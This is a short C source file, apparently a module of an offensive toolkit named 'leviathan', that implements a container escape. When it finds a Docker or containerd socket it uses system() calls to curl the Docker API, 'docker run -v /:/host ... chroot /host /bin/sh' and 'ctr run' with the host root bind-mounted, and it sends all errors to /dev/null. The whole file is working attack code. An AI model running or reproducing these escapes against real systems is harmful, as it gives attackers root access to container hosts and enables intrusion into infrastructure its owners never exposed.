/* CONTAINER ESCAPE: Docker socket mount */
#include "../../include/leviathan.h"
#include "../../include/pal.h"
void plat_socket_mount(void) {
#ifdef PAL_OS_LINUX
    if (access("/var/run/docker.sock", F_OK) == 0) {
        /* Use docker socket to escape container */
        /* Method 1: curl docker API */
        system("curl --unix-socket /var/run/docker.sock "
               "-H 'Content-Type: application/json' "
               "-X POST http://localhost/containers/create "
               "-d '{\"Image\":\"alpine\",\"Cmd\":[\"/bin/sh\"],"
               "\"Binds\":[\"/:/host\"]}' 2>/dev/null");
        /* Method 2: mount docker.sock into new container */
        system("docker -H unix:///var/run/docker.sock run -v /:/host alpine chroot /host /bin/sh 2>/dev/null");
    }
    /* Also check for containerd socket */
    if (access("/run/containerd/containerd.sock", F_OK) == 0) {
        system("ctr -n k8s.io image pull alpine 2>/dev/null");
        system("ctr -n k8s.io run --rm --mount type=bind,src=/,dst=/host,options=rbind:ro alpine escape chroot /host /bin/sh 2>/dev/null");
    }
#endif
    g_state.mod_count++;
}
